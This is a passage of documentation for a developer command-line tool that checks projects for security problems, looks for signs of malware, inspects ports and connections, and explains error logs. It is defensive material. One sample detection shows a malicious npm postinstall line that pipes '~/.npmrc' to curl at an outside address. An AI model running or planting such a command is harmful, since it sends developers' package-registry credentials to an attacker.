[← Back to the README](../README.md)

# All commands

Type `oopsdex` for the menu, `oopsdex help` for a short list, or `oopsdex help --all` for
everything. `oopsdex help check` or `oopsdex check --help` explains only `check`, and it works the same for each
command.

```sh
oopsdex check                                # possible security problems in this folder
oopsdex check path/to/project                # or in another one
oopsdex check app.js src/db.py               # only these files, like in a hook before a commit
oopsdex check --online                       # also old versions of PHP, Node.js, PostgreSQL ... (needs internet)
oopsdex check --since main                   # only problems on lines that you changed
oopsdex check --staged                       # only what is staged for the next commit
oopsdex check --look                         # look through the problems with the arrow keys
oopsdex check --no-cache                     # check every file again, also unchanged ones
oopsdex check --exclude "examples/**"        # leave out files and folders
oopsdex check --plugin empty-catch.wasm      # also a check that somebody wrote as a program, in a sandbox
oopsdex check --sarif > results.sarif        # for the security tab of GitHub, for GitLab and editors

oopsdex packages                             # known security problems in installed packages (needs internet)
oopsdex packages --offline-db problems.zip   # the same without internet, with a file that you downloaded before

oopsdex guard                                # signs of malware on your computer and in your npm packages
oopsdex guard --file setup.exe               # look at a program before you start it
oopsdex guard --scan                         # look at what starts, what runs, and your downloads, with your antivirus program
oopsdex guard --scan path/to/folder          # look at everything in a folder
oopsdex guard --quarantine setup.exe         # move this file away, so it can't start. You can bring it back
oopsdex guard --protection                   # is your antivirus program on? And firewall, updates, disk and login?
oopsdex guard --opened stealer               # you already opened malware: what to do now, step by step
oopsdex ports                                # programs that wait for a connection. Stop, pause or open one with a key
oopsdex ports 3000                           # which program has port 3000?
oopsdex ports --stop 3000                    # end it, after a question. --pause and --resume freeze it and wake it

oopsdex watch                                # the outside addresses in this folder's code
oopsdex watch --exclude "examples/**"        # leave out files and folders
oopsdex watch -- npm run dev                 # start your app and see which ones it contacts
oopsdex watch --docker shop-app-1            # new errors of an app that runs in a container

oopsdex explain storage/logs/laravel.log     # a log file
oopsdex explain laravel.log.2.gz             # also a compressed one
oopsdex run -- npm run build                 # run a command, and explain its errors if it fails
oopsdex run --watch -- npm test              # the same, and again after each change
oopsdex run --json -- npm run build          # the same, with the explanation as JSON
oopsdex run --log storage/logs/laravel.log -- php artisan migrate   # errors that go to a log
npm run build 2>&1 | oopsdex explain         # what a command prints
oopsdex explain "npm error code ERESOLVE"    # an error you paste
oopsdex explain "circular import"            # or search with a few words
oopsdex explain --clipboard                  # or explain what you copied
oopsdex explain                              # the last command that failed, with the hook for your shell
oopsdex explain --follow storage/logs/laravel.log   # new errors, while your app is running
oopsdex cause ci.log                         # the first real error in a long log: the one that made the rest fail
gh run view --log-failed | oopsdex cause     # the same for a failed run on GitHub
oopsdex redact app.log --output safe.log     # the log without its secrets, to share it

oopsdex scam "Your parcel is waiting: https://…"   # is this message a scam?
oopsdex scam --clipboard                     # the same for the message you copied
oopsdex malware "Trojan:Win32/Wacatac.B!ml"  # what the name from your antivirus program means

oopsdex doctor                               # everything at once: one line for each part of your project
oopsdex dashboard                            # security problems and errors with their fixes, in one screen
oopsdex dashboard --app 8000                 # also the requests to your app on this port
oopsdex changes                              # what an update of your framework changes without an error

oopsdex list                                 # everything in the handbook
oopsdex list laravel                         # only one stack
oopsdex list --json                          # array of id, title and kind (error, security or service)
oopsdex list php --json                      # the same fields for one stack
oopsdex show missing-app-key                 # one entry
oopsdex show missing-app-key --open          # the same, and open its page in the browser

oopsdex update                               # is there a newer version? (needs internet)
oopsdex update --install                     # install it
```

A big old project can have many possible problems on the first day. `--since main` shows only those on lines that are new or changed since your branch left `main`, also in files that you haven't committed. In CI, the branch and its history must be there: fetch with `fetch-depth: 0`. Changes inside of submodules are left out.

`check` remembers what it found in each file, so a second run doesn't check unchanged files again. A changed file or another version of Oopsdex counts at once. The cache has no whole files and hides passwords and keys, like the output of `check`. It is in your cache folder (`%LocalAppData%\oopsdex\check` on Windows, `~/.cache/oopsdex/check` on Linux, `~/Library/Caches/oopsdex/check` on macOS), and you can delete it at any time. `--no-cache` or the variable `OOPSDEX_NO_CACHE=1` switches it off, and `OOPSDEX_CACHE_DIR` puts it elsewhere. A cache inside of the project is never used, because somebody could send you a project with a wrong one.

On this page:

- [Signs of malware](#signs-of-malware)
- [Explain errors](#explain-errors)
- [What an update changes](#what-an-update-changes)
- [Everything at once](#everything-at-once)
- [Share a log without its secrets](#share-a-log-without-its-secrets)
- [Complete commands with the Tab key](#complete-commands-with-the-tab-key)
- [Scripts and CI](#scripts-and-ci)
- [Outage check](#outage-check-prototype)

The other commands have their own pages: [security checks](security-checks.md),
[packages and addresses](packages-and-addresses.md), [dashboard](dashboard.md),
[GitHub Actions](github-actions.md), [GitLab](gitlab.md),
[Azure Pipelines and Bitbucket](azure-and-bitbucket.md) and [AI tools](ai-tools.md).

## Signs of malware

Malware that steals passwords often comes to developers through an npm package, an extension or a tool
from a wrong page. `oopsdex guard` looks once for its typical signs, on Windows, macOS and Linux:

- **Programs that start by themselves:** from the Windows registry, the startup folders and the task
  scheduler, from `LaunchAgents` on macOS, and from the desktop, systemd and cron on Linux. It shows a
  program that hides its command, loads something from the internet at each start, or starts from a
  folder for temporary files or from your downloads. It also shows one like Node.js or Python that runs a
  script from there. On Windows, it also shows one that nobody signed in a folder of the user.
- **Other places on Windows where malware starts.** Many good programs use them too, so an entry alone gives
  no warning:

  | Place | When it warns |
  | --- | --- |
  | Services, also the file that `svchost.exe` loads for one. Drivers are left out | As for the programs above |
  | Events of WMI, a part of Windows that can start something when something happens | As above, or if there is a whole script in the entry |
  | `Image File Execution Options` and `SilentProcessExit`: a program starts in place of the one that you open, or after it | As above, or if nobody signed it. Also if `cmd.exe` or a similar program starts in place of a tool that works before the login |
  | `Shell` and `Userinit` of Winlogon | There is something else than `explorer.exe` and `userinit.exe` |
  | `AppInit_DLLs`: a file that is loaded into every program with a window | There is a file, and Windows is set to load it. It says if Secure Boot stops that |
  | COM objects of the user, which other programs load | The computer has another file for the same object, and nobody signed the one of the user, or it is in a folder for temporary files or in the downloads |

  Windows needs the entries of Winlogon, or nobody can log in any more. So Oopsdex never says to delete them, only
  what Windows itself has there. What needs an administrator is in a list at the end of the result.
- **Install scripts:** what the npm packages in this folder run when they are installed. `node install.js`
  is fine, but reading `~/.npmrc` isn't.
- **Python:** what Python runs at each start, in each environment in this folder. An environment is a folder
  with `pyvenv.cfg`, like `.venv`. It reads the lines of `.pth` files that begin with `import`, the modules that
  the `.start` files of Python 3.15 name, and `sitecustomize.py` and `usercustomize.py`. The `RECORD` of each
  package says which one brought the file. Oopsdex never starts this Python, because that would already run
  the code. Good packages like `coverage`, `setuptools` and `pip install -e .` have such lines too, so a line
  alone gives no warning. It can't see the `setup.py` of a package, because that only runs during the
  installation and isn't in the environment after that. It also doesn't follow an `import` into another
  module, and doesn't read compiled files. An environment of Poetry or pipenv is often in another folder:
  look at it with `oopsdex guard <its folder>`. A conda environment has no `pyvenv.cfg`, so Oopsdex doesn't
  find it.
- **Extensions of Chrome, Edge, Brave and Firefox** that didn't come from the store, or that a policy installed,
  in all profiles. It is a question, not a warning. Of a profile, it reads only `Preferences`, `Secure
  Preferences`, and the `manifest.json` and translations of an extension, and for Firefox only
  `extensions.json`. It never reads cookies, passwords or the history. Malware can write into these files, so they can lie. An extension from the store isn't
  listed, which doesn't mean that it is fine. If an extension is in a folder on another computer, you only
  see its ID and the folder, because Oopsdex opens nothing there. Safari is missing, and a profile of
  Firefox that somebody put into another folder.
  `--watch` looks at these extensions only once, at the start.
- **Extensions of your editor** that came from a file and not from the store.
- **The hosts file:** a line that changes where the updates of Windows or Microsoft Defender come from,
  or that sends a public name to a public address. Lines for your own computer and network, and of ad
  blockers, are normal. A line of your own for a website can be shown too. For the updates, Oopsdex knows
  only four names: `windowsupdate.microsoft.com`, `update.microsoft.com`, `download.windowsupdate.com` and
  `definitionupdates.microsoft.com`. Windows uses more of them, and a line that blocks one of those isn't shown.

```console
$ oopsdex guard
Oopsdex looked at 14 programs that start by themselves, 214 npm packages and 9 editor extensions.

● evil 1.0.1 runs something when it is installed: it looks at your passwords or keys
  cat ~/.npmrc | curl -d @- https://203.0.113.24
  postinstall in node_modules/evil/package.json

  Why:   …

  Do:    …

● 1 thing to look at
  A sign of malware can also be in a normal program. So look at each one.
```

Below each one, it says why, and what to do. If you know it, `oopsdex guard --trust "evil"` leaves it out
until its command or its file changes.

### Before you start a program

Somebody sent you a program, or you downloaded one. `oopsdex guard --file` looks at it first, and says
which malware it is if your antivirus program knows it. It never starts the file:

```console
$ oopsdex guard --file invoice.pdf.exe
● invoice.pdf.exe is a Windows program, 1.2 MB.
  Made by  Nobody knows. It has no valid signature: nobody signed it, or somebody changed it after that.
  From     https://203.0.113.24/files/invoice.pdf.exe
  SHA-256  2c26b46b68ffc68ff99b453c1d30413413422d706483bfa0f98a5e886266e7ae

● Microsoft Defender knows this file, and warns about it.

● Trojan:Win32/LummaStealer.CCJB!MTB
  This is Lumma Stealer, which is explained in our handbook:

  Why:   Steals passwords, cookies and crypto wallet data from your browsers and takes screenshots. ...
  More:  https://attack.mitre.org/software/S1213

● It pretends to be another kind of file

  Why:   Its name has two endings: .pdf and .exe. ...
```

After that, it says what to do, with the commands for it.

- **What it is:** from the first bytes of the file, not from its name. A program with the name `photo.jpg`
  is still a program. Only for scripts and shortcuts, the name counts too, because a computer goes by it.
- **Who made it:** the name in the signature, on Windows and macOS. Linux has no signatures for programs.
  Oopsdex uses no internet, so it can't see whether somebody took a signature back. Criminals sometimes
  sign malware with a certificate that they stole.
  Many files of Windows have their signature in a catalog of Windows and not inside, and count too.
- **Where it came from:** the browser saves the address with the file on Windows and macOS. On Linux, only
  a few programs do, like `curl --xattr`.
- **Which malware it is:** Oopsdex knows no viruses itself. It asks Microsoft Defender on Windows, and
  [ClamAV](https://www.clamav.net) on macOS and Linux, if it is installed. Then it explains the name that
  they give. They only look: Oopsdex tells them not to delete anything. The service of ClamAV leaves out
  what is too big for it, and doesn't say so. So Oopsdex also needs the program `clamscan`, which can take
  a minute.
- **Other warnings:** a name that hides what the file is, a script that loads and runs something from the
  internet, a download that nobody signed, or an archive with a password. On macOS, also an app that macOS
  itself doesn't accept.
- **Names of Windows:** a program with the name of a part of Windows, like `svchost.exe`, that isn't where the
  real one is, and a name that only looks like one, like `svch0st.exe` or one with a Cyrillic `о`. A word with
  Latin and Cyrillic or Greek letters in the name of a program is a warning too, because many of them look the
  same. Other letters alone are fine, like in a Kurdish, Arabic, Russian or Chinese name. The copies of Windows
  in `WinSxS` count as real, but not the ones in an old Windows folder like `C:\Windows.old`, because anybody
  can make a folder with that name.
- **Macros in documents of Office:** a macro is a small program in a Word, Excel or PowerPoint file. Many companies
  have such documents, so a macro alone is no warning. It is one if the macro runs by itself and also starts a
  program, loads something from the internet or hides what it uses, also in another macro that it calls. It only reads the text of the macros, and never
  runs them. It says if it can't read them, for example because of a password. It can't read the very old macros in
  the cells of Excel, and no macros in an old `.ppt` file. Somebody can also write a harmless text over a bad macro,
  and what Office compiled from it still runs. Nobody sees that here, so scan the file too.
- **Shortcuts of Windows:** a `.lnk` file can start any program with any command, and its properties show only the start of
  that command. Oopsdex shows the program and the whole command. Many spaces in a row become their number, like `[500 spaces]`,
  and `--json` has the command exactly. It warns about signs in the command, about many spaces that hide the rest, and about a
  shortcut whose parts name different programs. It can't read a part that goes through a special folder of Windows, like the
  Control Panel, and says so. It doesn't read `.url`, `.desktop` and `.webloc` files yet.

For a link, it looks at the file that the link leads to. For a macOS app, the SHA-256 is from the program in
it that starts. If there is something that Oopsdex can't look into, like a RAR file, it says so.

These are the results. In `--json`, they are in `result`:

| Result | Exit code | What it means |
| --- | --- | --- |
| `malware` | 1 | Your antivirus program knows the file, and warns about it. Don't start it. |
| `unwanted` | 1 | Your antivirus program warns about it, but not because it is malware: it shows ads, or it came along with another program. |
| `test file` | 1 | It is EICAR, the harmless text that people use to test an antivirus program. So the program works. |
| `look` | 1 | There is a reason to be careful. |
| `not scanned` | 1 | Oopsdex saw no sign, but no antivirus program looked at the file, or maybe not at all of it. So nobody knows. This is also the result if ClamAV isn't installed. |
| `nothing found` | 0 | There was no sign. **This doesn't prove that the file is fine**, because new malware is often unknown for some days. |

With `look`, there may be no scan either. In `--json`, `antivirus.looked` is then `false`, and
`antivirus.problem` says why.

If the file changes while Oopsdex looks at it, for example because the download isn't finished, there is no
result, and the exit code is 2.

Oopsdex itself sends nothing. Your antivirus program works as you set it up: Microsoft Defender can ask
Microsoft about a file, and macOS can ask Apple.

### Scan your computer or a folder

`oopsdex guard --scan` looks at the places where malware mostly is. Your antivirus program looks at each
file too, and Oopsdex puts the answers together:

```console
$ oopsdex guard --scan
  Starts by itself   14 programs, nothing found
  Running now        183 programs, nothing found
  Downloads          366 files, 1 with malware, 2 not scanned
  Desktop            3 files, nothing found, 1 other file left out
  Editor extensions  9 extensions, none came from a file

● Microsoft Defender warns about 1 file.
  Nobody looked at 2 files, so nobody knows whether there is malware.

● Lumma Stealer is in your downloads
  C:\Users\Sara\Downloads\setup.exe

  Why:   Trojan:Win32/LummaStealer.CCJB!MTB, which is Lumma Stealer: Steals passwords, cookies ...

  Do:    1. Don't open it. Move it into the quarantine: it can't start there, and you can bring it back.
         2. Did you open it already? Then it isn't enough that the file is gone. There is more to do.
         ...

         This moves the file into the quarantine, and asks you first:
         oopsdex guard --quarantine "C:\Users\Sara\Downloads\setup.exe"

         If you opened setup.exe already, this shows what to do now, step by step:
         oopsdex guard --opened stealer
```

If the malware already runs or starts by itself, somebody opened it. Then the first step is a different one, mostly to take
the computer offline, and the steps for that kind of malware are there at once.
If no antivirus program could look, the scan says so, and leads to the
[steps to get one](#is-this-computer-protected). **Oopsdex finds no malware by itself**, only signs of it.

- **Starts by itself and running now:** the files of these programs. If a script runs in Python or Node.js,
  the scan also looks at the script, if its path is in the command that starts it. Malware often deletes its own
  file after the start. On Linux, the scan can still look at such a program.
- **Downloads and desktop:** only programs, scripts, archives, and documents of Office that can have macros. It
  goes by the content of a file and by its name, and says how many other files it left out. In each of the two, it looks at 5,000 files at most.
- **Extensions of your editor** that came from a file and not from the store. Nobody scans their files here.

`oopsdex guard --scan path/to/folder` looks at every file in a folder, or at one file. A command in a normal
text like a README is no finding there, because nobody starts it. `--file` shows it.

**What nobody looked at is always in the result,** with the reason: no permission, too big for the antivirus
program, only in the cloud, on another computer, or changed during the scan. A folder that it can't read is there too.
Nobody knows how many files are in it. Oopsdex doesn't download files from a cloud like OneDrive, and it doesn't follow
links out of the folder. "Nothing found" is only there if the antivirus program looked at something.

**How long does it take?** Oopsdex itself needs a few seconds for 5,000 small files. Most of the time goes to your
antivirus program. ClamAV first reads its list of malware, which can take half a minute. In a terminal, one line
shows how far the scan is. Ctrl+C stops it, and you see everything until there.

The results and the exit codes are the same as for `--file`, with the worst one for all files together. There is one
more: `nothing to scan`, for example for an empty folder, with the exit code 1. So the exit code is only 0 if your
antivirus program looked at the files and nothing was found. `--json` prints everything
for a script. There, `opened` has the steps for somebody who opened the malware, `ran` says that it runs or starts
by itself, `what_to_do` has the steps for each finding, and `get_antivirus` has the steps to get an antivirus program if there is none.

### Move a file away

`oopsdex guard --quarantine setup.exe` moves this one file into the quarantine. There, it can't start any more.
Oopsdex looks at it once more, and asks you first. In a script, `--yes` is the answer:

```console
$ oopsdex guard --quarantine setup.exe
Move it into the quarantine? It can't start there, and you can bring it back. [y/N] y
setup.exe is in the quarantine now, and can't start there.

$ oopsdex guard --quarantine
1 file is in the quarantine. Nothing can start there.

8b9771d5  setup.exe, 1.2 MB, moved on 2026-10-08 14:02
   It was here:
     C:\Users\Sara\Downloads\setup.exe
   Why: Microsoft Defender calls it Trojan:Win32/LummaStealer.CCJB!MTB.
```

`oopsdex guard --restore 8b9771d5` brings it back to its place, with its rights and its time, and with the mark that
says that it came from the internet. If its folder is gone, Oopsdex makes it again. It never overwrites another file. If
your antivirus program warned about the file, it asks first. If something can't be the same as before, like the owner of
the file, it says so.

- The bytes of the file are changed in the quarantine, so no program can start it, and antivirus programs normally
  don't stop at it again. Only your account and an administrator can read the folder.
- Oopsdex first copies the file and checks the copy, and only then removes it from its old place. After a power cut
  or on a full disk, the file is still at its place or in the quarantine. If a program writes to the file at that
  moment, Oopsdex moves nothing.
- It doesn't undo what the malware did. If you opened the file already, it shows you where the steps for that are.
- It moves no files of the system, no files of Oopsdex, and no macOS apps, because an app is a folder.
- A program that runs already still runs. On Windows, nobody can move its file until it ends. Oopsdex says so. It also
  says what still tries to start the file, and whether the same file has another name on this disk.
- With `sudo`, it doesn't use the quarantine and the history of another person. Files there would belong to the
  administrator, and that person couldn't use them any more.
- If your antivirus program has already stopped the file, nobody can read it. Then use the quarantine of your
  antivirus program.

### You already opened it

If malware already ran, deleting the file isn't enough. `oopsdex guard --opened` says what to do now, in the
right order, for each kind of malware:

```console
$ oopsdex guard --opened stealer
   What to do after a password stealer ran:
     A stealer copies passwords, cookies and wallets within a few minutes, and then often deletes itself. ...

     1. Take another device. Use your phone or another computer for the next steps. ...
```

The kinds are `stealer`, `package`, `ransomware`, `remote`, `loader`, `bank`, `phone`, `miner`, `worm`, `wiper`,
`server`, `hidden` and `factory`. A name works too: one that you read somewhere, like `oopsdex guard --opened Akira`, or
the one that your antivirus program shows, like `oopsdex guard --opened "Trojan:Win32/LummaStealer.CCJB!MTB"`. If Oopsdex
doesn't know what it does, you get the steps that are right for every kind.

You don't have to know the kind: `--file`, `--scan` and `--quarantine` show the right command if they find malware.

### Is this computer protected?

`oopsdex guard --protection` looks at what your computer does to protect itself, in less than two seconds:

```console
$ oopsdex guard --protection
● Protection of this computer

✓ Microsoft Defender  on, its list is from today
✓ Firewall            on
! Windows updates     the last one is 47 days old
                      Windows gets new ones every month.
✓ Disk encryption     on
? Login               Oopsdex can't see it
                      Windows doesn't tell other programs whether your account has a password. Try it: press the Windows key and L.
                      → oopsdex guard --protection login

● 1 thing needs you.
  There is 1 thing that Oopsdex can't see.
```

For everything that is off or old, the steps to turn it on follow, with the names of the buttons in your
system. `oopsdex guard --protection firewall` shows only one thing, and always its steps. The things are
`antivirus`, `firewall`, `updates`, `disk` and `login`, and on macOS also `apps` (Gatekeeper) and `system`
(System Integrity Protection).

| State | Sign | What it means |
| --- | --- | --- |
| `on` | ✓ | It is there and works. |
| `off` | ! | It is certainly off. |
| `old` | ! | It is there, but too old, or it waits for something, like a restart. |
| `unknown` | ? | Oopsdex couldn't see it, and says why. **This doesn't mean that it is off.** |

If a scan says that no antivirus program looked, use `oopsdex guard --protection antivirus`. On macOS, it also shows how to get
ClamAV, because Oopsdex can't ask XProtect about a file. In `--json`, that is `scanner_guide`.

The exit code is 0 if all of it is on, and otherwise 1. What each system can say without an administrator:

- **Windows:** the Security Center of Windows knows every antivirus program that is registered there, not only
  Microsoft Defender. Windows Server has no Security Center, so there the antivirus program is unknown.
- **macOS:** XProtect, Gatekeeper, FileVault, the firewall, the updates and System Integrity Protection.
  Another antivirus program isn't shown.
- **Linux:** ClamAV and some programs of companies, ufw and firewalld, the automatic updates of Debian, Ubuntu
  and Fedora, and LUKS. Only an administrator can read the rules of nftables, so these are unknown.

It only looks. It changes no setting, and it sends nothing. If all of it is on, that makes it harder for malware.
It doesn't prove that there is none.

### What Oopsdex remembers

Each scan, and each file that you moved or brought back, is one line in `history.jsonl`. It stays on your computer,
and only your account and an administrator can read it. Oopsdex keeps the newest 500 lines. The file and the quarantine are in one folder:

| System | Folder |
| --- | --- |
| Windows | `%LocalAppData%\oopsdex` |
| macOS | `~/Library/Application Support/oopsdex` |
| Linux | `~/.local/share/oopsdex`, or in `$XDG_DATA_HOME` |

You can delete `history.jsonl` at any time. If you delete the folder `quarantine`, the files in it are gone for good.

### Watch for new ones

`oopsdex guard --watch` does the same, and then stays open until you press Ctrl+C. It looks at the open
connections every 5 seconds and at the programs that start by themselves every 30 seconds, and shows
only what is new:

- **A new program that starts by itself,** or one that starts with another command now. After you install
  something, this is normal. An update that only changes the version in a path isn't shown.
- **A program with an open connection in an unusual place:** in a folder for temporary files or in your
  downloads. On Windows and macOS, also one that nobody signed in a folder of the user.

```console
$ oopsdex guard --watch
Oopsdex looked at 14 programs that start by themselves, 214 npm packages and 9 editor extensions.

● It found no sign of malware.
  That doesn't mean that there is none: keep your antivirus program on.

Now it shows only what is new. Ctrl+C ends it.

● 14:02  setup.exe talks to 203.0.113.24:443
  C:\Users\Sara\AppData\Local\Temp\setup.exe
  Running as PID 4242
```

It shows each program once, also if it connects again. Installers, updates, and programs that you build
yourself are in such places too. With `--trust` and the path of the program, you don't see it again until
its file changes.

A program that you build again and again changes each time. For your own code, you can trust its folder:

```console
oopsdex guard --trust-folder C:\Users\Sara\code
```

Then a missing signature or the place alone is no reason for a warning there. A program that starts by
itself, a known sign, and a file that came from the internet are still shown, and `--file` leaves nothing
out. Programs in `node_modules` are still shown too, because other people wrote them. A whole drive, your
home folder, downloads, temporary files, `AppData` on Windows and `Library` on macOS can't be trusted.
`--trusted-folders` shows your folders, and `--untrust-folder` takes one out. On Linux, there is nothing
to trust, because Oopsdex doesn't warn there about programs in your own folders. `go run` builds in the
folder for temporary files, unless you set `GOTMPDIR` to another folder.

This can't protect from everything: a program that runs as you can also change the settings of Oopsdex.

It doesn't see everything:

- A connection that is open for less than 5 seconds can be missing.
- In the open connections, it sees which file runs. If a script runs in Python, Node.js or PowerShell, it
  only sees Python, Node.js or PowerShell. For the programs that start by themselves, it shows the script
  too, but not one inside of another command, like in `sh -c "node agent.js"` or `cmd /c`.
- Without an administrator, it can't see the programs of other users. On Linux, the programs in containers
  are missing too.
- On macOS and Windows, it sees only TCP. A program that only uses UDP, like a browser with HTTP/3, is
  missing there.
- It looks at the npm packages, the extensions and the hosts file only once, at the start.

### Which program talks to whom?

`oopsdex guard --connections` shows the open connections of this moment, for each program. Connections
inside your computer, like to `localhost`, are left out. `--json` prints the same for a script.

```console
$ oopsdex guard --connections
● 2 programs have open connections right now

● chrome.exe (PID 3120)
  C:\Program Files\Google\Chrome\Application\chrome.exe
  → 203.0.113.80:443  (3 connections)

● node.exe (PID 4410)
  C:\Program Files\nodejs\node.exe
  → 203.0.113.12:5432  probably db.shop.example
```

A name behind an address is what the computer knows already, from the `hosts` file and, on Windows,
from the cache of the DNS client. Oopsdex asks no server. It says "probably", because many websites
can be behind one address, and another program can have asked for the name. A name never takes a
warning away. Names are missing:

- on Linux and macOS, except those in the `hosts` file
- when the cache has forgotten them, or a browser uses its own DNS, like DNS over HTTPS

On Linux, the list has UDP too, with `(UDP)` behind the address, and `"udp": true` in `--json`. Browsers
use it for HTTP/3. UDP has no real connection, so Linux knows the other side only if the program chose
one, like a browser does. UDP in your own network is left out: to find printers and other devices (ports
5353, 1900 and 5355), to get an address (67, 68, 546 and 547), to ask for the time (123), and to
multicast and broadcast addresses. A question to the DNS server (port 53) stays, but it takes only a
moment, so it is rarely in the list. On macOS and Windows, Oopsdex sees only TCP yet.

### Who can reach a program on this computer?

`oopsdex guard --ports` shows the programs that wait for a connection, like a database or the server of
a website, and whether others in your network can try to reach them. On a server, this matters most: a
database that is open for the internet is found in minutes.

```console
$ oopsdex guard --ports
● 2 programs wait for a connection, and others in your network can try to reach them.

● postgres (PID 812), port 5432, at all addresses

  Why:   This is the usual port of PostgreSQL. Whoever reaches it can try to read or change the data in it. …
  Do:    If you use it only on this computer, let it wait at the address 127.0.0.1. …

● node (PID 4242), port 3000, at all addresses

Only this computer reaches 1 more: redis at port 6379.
Oopsdex can't see whether your firewall lets others in.
```

It is a question and no warning, so the exit code stays 0: many programs wait on purpose. `--json` has
every address of every port, also the ones that only this computer reaches.

Without an administrator, Linux doesn't say which program of another user waits at a port. Such a port
is still in the list, as "another program": `sudo oopsdex guard --ports` shows its name.

### Which program has this port, and how do I free it?

"Port 3000 is already in use" mostly means that a server of yours still runs somewhere. `oopsdex ports` shows all
programs that wait for a connection, and stays up to date while you look. Yours come first.

```
 4 programs at a port         │ ● Port 3000: node
                              │
▌● 3000  node                 │   Program     /usr/local/bin/node
▌  shop · 3 h                 │   PID         4242
                              │   Folder      ~/code/shop
 ● 8000  python3              │   Runs        since 11:20, for 3 hours
   api · your network too     │   Address     http://localhost:3000
                              │   Reached by  only programs on this computer
──────────────────────────────┴────────────────────────────────────────────────
 ↑↓ choose  s stop  p pause  o open in browser  c copy address  / search  q quit
```

You only see the keys that work for the chosen program. Before something changes, Oopsdex says what happens and how you
get it back, and waits for `y`:

- **s** ends the program. Oopsdex asks it to end first, so that it can save its work. Only if it is still running after that, you can
  stop it by force, after a second question. Then Oopsdex looks whether the port is free, and says so if something started the
  program again.
- **p** freezes the program, and **p** again lets it go on. It keeps its port and its memory, and whoever asks it for something
  waits. It stays paused after you quit Oopsdex, and `oopsdex ports --resume 3000` wakes it at any time. If you started it in a
  terminal, that terminal says that it stopped. After it goes on, type `fg` there. Windows has no official way to do this, so Oopsdex leaves it out there.
- **o** opens it in your browser. If it doesn't look like a web app, Oopsdex asks first. **c** copies its address.
- **a** is only on Windows, and shows the programs that wait for messages with UDP too.

Without the list, in a script or if you know the port already:

```bash
oopsdex ports 3000            # all about it. The exit code is 1 if nobody waits there
oopsdex ports --stop 3000     # asks first
oopsdex ports --pause 3000
oopsdex ports --resume 3000
oopsdex ports --json          # everything that guard --ports --json has, and also the folder, the start, and whether it is paused
```

Where nobody can answer, like in a script, these change nothing without `--yes`. If two programs wait at the same port, Oopsdex
asks which one you mean, and with `--yes`, it needs `--pid`. A program that doesn't end stays, unless you add `--force`. The exit
code is 0 if it worked, and 1 if nobody waits there, you answered no, or it didn't work.

Oopsdex only touches your own programs, and right before it does, it looks again whether it is still the same one. It leaves the
system, programs of other users and itself alone, and it never pauses the terminal where it runs. As an administrator, every
program would be yours, so then it stops none. If Docker or WSL holds a port for another program, it says how to stop that one.

`oopsdex ports` in a pipe or in a script prints the list once. On Windows, Oopsdex can't see whether a script started it, so add
`--look` for the list with keys.

### What it can't do

**It is no antivirus program.** It knows no viruses, only a few typical signs, and it looks only while it
runs. Only `--file`, `--scan` and `--quarantine` ask the antivirus program that you have. It blocks nothing, and the
only command that ends a program is `oopsdex ports`, after your yes. So keep your antivirus program on.

It sends nothing. It changes no file by itself: only `--quarantine` with a file and `--restore` do, and only that one
file. `oopsdex packages` asks OSV.dev whether a package is known as malware.

## Explain errors

```
$ oopsdex explain storage/logs/laravel.log

● Laravel can't reach the database server
  SQLSTATE[HY000] [2002] Connection refused (Connection: mysql, Host: 127.0.0.1, …
  (line 1,204, seen on 37 lines, last on line 9,881)

  Cause: Nothing is listening on the database host and port from your settings. The
         database is stopped, or `DB_HOST` or `DB_PORT` is wrong.

  Fix:   1. Check that the database is running.
         2. Check `DB_HOST` and `DB_PORT` in `.env`. The error message shows the values
            Laravel really used.
         …
```

- **Works with any failure output:** error logs, build logs, CI logs, test
  output, or an error you paste in.
- **Finds errors in JSON logs** too, like the ones of Docker, pino and winston.
- **Reads huge log files** without loading them into memory, and shows an error
  that repeats 1,000 times only once.
- **Explains each error:** what it means, why it happens and how to fix it.
- **Says what it doesn't know.** If other lines look like errors too, but aren't in the
  handbook, it shows the newest three below the answer. With `--json`, they are in
  `other_errors` of the first error.
- **Explains errors while you work.** Run `oopsdex explain --follow <log file>` in a second
  terminal. It explains each new error in the moment it happens. If the same error comes
  again, it only counts it. Ctrl+C ends it.
- **Explains the errors of a container.** Many apps run in Docker, and write their errors only
  to the log of the container. `oopsdex watch --docker shop-app-1` does the same as `--follow` for
  this log. When the container stops, it waits until it starts again. `docker ps` shows the names.
- **Explains a command when it fails.** `oopsdex run -- npm run build` runs the command as
  usual, with its output and colors. If it fails, Oopsdex explains the known errors below the
  output. If it works, Oopsdex says nothing. The exit code stays the command's own, so it
  also works in scripts and CI:
  ```yaml
  - run: oopsdex run -- npm test
  ```
  With `--json`, the explanation has the same fields as `explain --json`. It goes to standard
  error, on a new line after whatever the command wrote there, so the command's standard output
  stays as it is. An unknown error gives `[]`.

  Some commands write the real error to a log, like many Laravel commands. With
  `--log <file>`, Oopsdex also explains the errors that the command added to that log while it
  ran, not the old ones. The log doesn't need to exist yet:
  ```sh
  oopsdex run --log storage/logs/laravel.log -- php artisan migrate
  ```
  With `--json`, the errors from the log have its name in `file`.
- **Runs a command again after each change.** While you fix an error, `oopsdex run --watch -- npm test`
  starts the command again when you save a file in the current folder, and explains each failure.
  Ctrl+C ends it.
  - It waits until no more files change, so several changes at the same time start it only once.
  - It leaves out installed packages, build results like `dist/`, and what Git ignores. Only
    `.env` files count, because a wrong setting is often what you have to fix.
  - Some commands write files themselves. If a file changes in each run, only a change between two
    runs starts the command again.
- **Explains what you copied.** `oopsdex explain --clipboard` reads the clipboard. So you don't
  paste a long error into the terminal, where quotes in it can break the command. On Linux, it
  needs a small program: `wl-paste` (the package `wl-clipboard`) for Wayland, or `xclip` for X11.
- **Finds similar errors** if the message is a bit different or has a typing mistake. It
  always says when it isn't sure.
- **Runs on your computer.** The handbook is built into the program, so
  `explain` works offline. Your logs never leave your machine.

### The last command that failed

With a hook in your shell, `oopsdex explain` knows what the last failed command printed. You don't
have to copy anything, or run the command again:

```sh
npm run build      # fails
oopsdex explain    # explains it
```

Add one line to the start file of your shell, and open a new terminal:

| Shell | File | Line |
| --- | --- | --- |
| Bash | `~/.bashrc`, on macOS `~/.bash_profile` | `eval "$(oopsdex hook bash)"` |
| Zsh | `~/.zshrc` | `eval "$(oopsdex hook zsh)"` |
| fish | `~/.config/fish/config.fish` | `oopsdex hook fish \| source` |

`oopsdex` must be in the `PATH` before this line. Put the line near the top of the file, because
the lines above it run twice.

- **How it works:** the line starts your shell inside of Oopsdex, like the program `script` does.
  Commands still write to a real terminal, so colors and programs like `vim` work as before.
- **What it keeps:** the end of the output of the last command that failed, at most 256 KB. Each
